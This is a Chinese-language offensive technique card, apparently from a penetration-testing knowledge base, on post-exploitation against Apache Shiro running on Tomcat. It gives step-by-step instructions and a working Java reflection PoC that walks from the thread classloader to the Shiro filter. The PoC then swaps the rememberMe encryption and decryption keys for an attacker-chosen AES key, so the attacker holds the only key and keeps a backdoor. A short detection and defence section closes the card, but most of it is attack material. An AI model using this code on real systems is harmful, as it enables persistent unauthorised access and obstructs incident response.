---
id: web-java-framework-shiro-runtime-reflect-replace-rememberme-cipherkey
title: 运行时反射替换 Shiro rememberMe 密钥：ShiroFilterFactoryBean→securityManager→rememberMeManager 改 encryption/decryptionCipherKey
type: scenario
domain: web
path: web/java/framework/shiro
technique: shiro-runtime-replace-rememberme-cipherkey
aliases:
- 修改 Shiro key
- setEncryptionCipherKey
- setDecryptionCipherKey
- runtime 改 rememberMe 密钥
- filterConfigs 找 ShiroFilterFactoryBean
- rememberMeManager 反射
- Shiro 密钥轮换攻击
tags:
- java
- shiro
- rememberme
- cipherkey
- reflection
- persistence
- post-exploitation
- tomcat
- spring
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-11-16'
updated: '2026-11-16'
verification:
  verified_by: verifier-V848
  verified_at: '2026-11-16T06:49:59+08:00'
  notes: 已对照原文与全部5图核对：图02 ShiroFilterFactoryBean→DefaultWebSecurityManager→CookieRememberMeManager→encryptionCipherKey/decryptionCipherKey 对象层次、图03 filterConfigs.put(name,filterConfig) 及 name=shiroFilter、图04 HashMap 键 shiroFilter→ApplicationFilterConfig(filter=SpringShiroFilter)、图05 遍历 entry 取 filter 后按类名 contains(ShiroFilterFactoryBean) 识别均与卡一致；反射链 thread→contextClassLoader→resources→context→filterConfigs、securityManager/rememberMeManager 取父类字段、setEncryptionCipherKey/setDecryptionCipherKey 传 FcoRsBKe9XB3zOHbxTG0Lw==（16字节 AES key）与原文代码一致；『按 name 匹配 shiroFilterFactoryBean 会因 @Bean(name=shiroFilter) 失败、改按类名判断』的问题与修复也一致。dedup复核：与 heapdump 读 key、弱 key、内存马投递等为related非同链；dup-scan无pair。原文无版本区间。未验证点：未复跑。
---

## 一句话结论

在已获得 Shiro 应用代码执行的进程里，可沿当前线程的 classloader → `StandardContext` → `filterConfigs` 找到 Shiro 的 FilterConfig，按 `filter` 字段的类名识别 `ShiroFilterFactoryBean`（不依赖 bean name 是 `shiroFilter` 还是 `shiroFilterFactoryBean`），反射取 `securityManager` → `rememberMeManager`，调用 `setEncryptionCipherKey`/`setDecryptionCipherKey` 把 rememberMe 的加解密密钥替换为攻击者指定的值——此后旧 key 生成的 rememberMe 全部失效，只有攻击者能用新 key 继续伪造身份或投递利用链。

## 原理

- **rememberMe 密钥是运行时可变的字段**：Shiro 用 `CookieRememberMeManager`（继承 `AbstractRememberMeManager`）中的 `encryptionCipherKey`/`decryptionCipherKey` 对 rememberMe Cookie 做加解密；这两个字节数组由 setter 修改后立即生效，不需要重启或改配置。
- **filterConfigs 里能找到 Shiro 的 Filter**：Tomcat `StandardContext` 维护 `filterConfigs`（`HashMap<String, ApplicationFilterConfig>`），Shiro 的 `SpringShiroFilter`（由 `ShiroFilterFactoryBean` 生成）注册在其中。bean name 可能是 `shiroFilter` 或 `shiroFilterFactoryBean`，直接按 name 匹配会漏；而 `ApplicationFilterConfig.filter` 字段保存的 Filter 对象类名一定包含 `ShiroFilterFactoryBean`（如 `ShiroFilterFactoryBean$SpringShiroFilter`），按类名判断更稳。
- **反射链**：`Thread.currentThread()`（Tomcat `TaskThread`）→ `contextClassLoader`（WebappClassLoader）→ `resources` → `context`（`StandardContext`）→ `filterConfigs`；遍历每个 entry，取 `value` 的 `filter` 字段，命中 Shiro 后取 `filter` 的父类字段 `securityManager`，再取 `securityManager` 父类字段 `rememberMeManager`。
- **改 key 的效果与动机**：旧密钥一旦泄露，多个攻击者/工具都能伪造 rememberMe；替换成只有攻击者知道的新 key 后，旧 key 的利用链全部失效（包括其他攻击者与依赖旧 key 的检测/应急工具），同时管理员已签发的 rememberMe 会话也失效。攻击者凭新 key 可继续构造 rememberMe 载荷或作为持久化后门，直到应用重启/重新初始化。
- **为什么成立**：运行时对象字段可写 + 反射可达 + 密钥未做不可变保护；本质是把「密钥泄露」从读取升级为「密钥控制」。

## 触发条件

- 已在目标 Shiro 应用中取得 Java 代码执行（反序列化、表达式注入、内存马等）。
- 应用使用 rememberMe（`CookieRememberMeManager`）且部署在 Tomcat（需要 `StandardContext.filterConfigs`）。
- 攻击者代码能反射访问 Tomcat 内部类与字段（常规应用 classloader 可见）。
- 替换密钥不需要知道旧密钥；若还要立刻用新 key 伪造载荷，需要知道 rememberMe 序列化格式与 principal 结构。

## 利用步骤

1. 从当前线程取 classloader：`Thread.currentThread()` → `getContextClassLoader()`（Tomcat 下为 WebappClassLoader）。
2. 反射 `resources` → `context` 得到 `StandardContext`；或按目标版本沿 context 相关字段逐层取。
3. 反射读 `context.filterConfigs`（HashMap），遍历所有 FilterConfig。
4. 对每个 value 反射取 `filter` 字段，判断 `filter.getClass().toString().contains("ShiroFilterFactoryBean")`；命中即目标。
5. 从 filter 反射父类字段 `securityManager`，再从 `securityManager` 反射父类字段 `rememberMeManager`（`CookieRememberMeManager`）。
6. 反射调用 `setEncryptionCipherKey(byte[])` 与 `setDecryptionCipherKey(byte[])`，传入攻击者 base64 解码得到的密钥（AES 为 16 字节；GCM 版本按目标实现）。
7. 用新 key 构造 rememberMe Cookie 验证（或等待后续利用）；同时确认旧 key 载荷不再生效。应用重启会重新初始化密钥，改 key 的持久性仅限当前进程生命周期。

## PoC

```java
// 反射取值/调用辅助（省略异常处理）
Thread th = Thread.currentThread();
ClassLoader cl = th.getContextClassLoader();

// 1) classloader -> resources -> context (StandardContext)
Object resources = getFV(cl, "resources");
Object context   = getFV(resources, "context");

// 2) context.filterConfigs
java.util.Map<String, Object> filterConfigs = (java.util.Map<String, Object>) getFV(context, "filterConfigs");
for (Object cfg : filterConfigs.values()) {
    Object filter = getFV(cfg, "filter");
    // 3) 按类名识别 ShiroFilterFactoryBean（兼容自定义 bean name）
    if (filter.getClass().toString().contains("ShiroFilterFactoryBean")) {
        Object securityManager = getFV(filter, "securityManager");      // 父类字段
        Object rememberMeManager = getFV(securityManager, "rememberMeManager");
        byte[] newKey = java.util.Base64.getDecoder().decode("FcoRsBKe9XB3zOHbxTG0Lw==");
        // 4) 替换加解密密钥
        rememberMeManager.getClass().getSuperclass()
            .getDeclaredMethod("setEncryptionCipherKey", byte[].class)
            .invoke(rememberMeManager, new Object[]{newKey});
        rememberMeManager.getClass().getSuperclass()
            .getDeclaredMethod("setDecryptionCipherKey", byte[].class)
            .invoke(rememberMeManager, new Object[]{newKey});
        break;
    }
}
```

说明：`securityManager`/`rememberMeManager` 在 Shiro 的类层次中可能位于父类，反射时需按实际声明类 `getDeclaredField` 并逐级向上；原文实现还处理了 `filterConfigs` 的键为 `shiroFilter`（设置了 `@Bean(name=...)`）时直接按 name 匹配失败的问题，改为按 `filter` 类名判断。

## 变体与关联

- 与 [[web-java-framework-shiro-actuator-heapdump-key-account-forgery]] 的对比：该卡从 heapdump 读取现有 rememberMe 密钥并伪造身份（读 key）；本卡在代码执行后运行时替换密钥（写 key），用于锁死旧 key、独占 rememberMe 后门，方向不同。
- 与 [[web-java-framework-shiro-configured-weak-cipherkey-rememberme-rce]] 的对比：该卡利用配置的弱/硬编码 key 直接构造 rememberMe 反序列化；本卡不依赖默认 key，针对已控进程的密钥轮换。
- 变体：替换后用新 key 继续投递 CC/Beanutils 利用链或内存马；Shiro 1.7+/GCM 模式按 `GcmEncrypt` 对应实现调整密钥与格式；多 Shiro Filter（多 context）需逐个检查。
- 关联：[[web-java-framework-shiro-rememberme-spring-interceptor-memshell-classdata]]、[[web-java-framework-shiro-rememberme-two-stage-memshell-loader]]（改 key 后继续投递内存马）。
- 边界：应用重启后密钥恢复初始值；密钥由外部 KMS/动态生成并在每次启动时重新写入时，改 key 只影响当前进程；RASP/强封装阻断反射时失败。

## 检测与防御

- 检测：监控对 `StandardContext.filterConfigs`、`ShiroFilterFactoryBean`、`rememberMeManager`、`setEncryptionCipherKey` 的反射访问；同一应用内 rememberMe 突然全部失效、旧载荷被拒绝，可能说明密钥被替换；RASP hook `setAccessible` 与注册表遍历。
- 防御：密钥管理加入不可变/远程配置并在运行时校验；部署 RASP 监控反射改动安全对象；发现入侵后重启应用并轮换密钥，避免攻击者独占新 key；对内存马做定期排查。
- 应急注意：如果只重置配置中的默认 key 而不重启，攻击者运行时改过的 key 仍有效；必须重启进程或重新初始化 `rememberMeManager`。
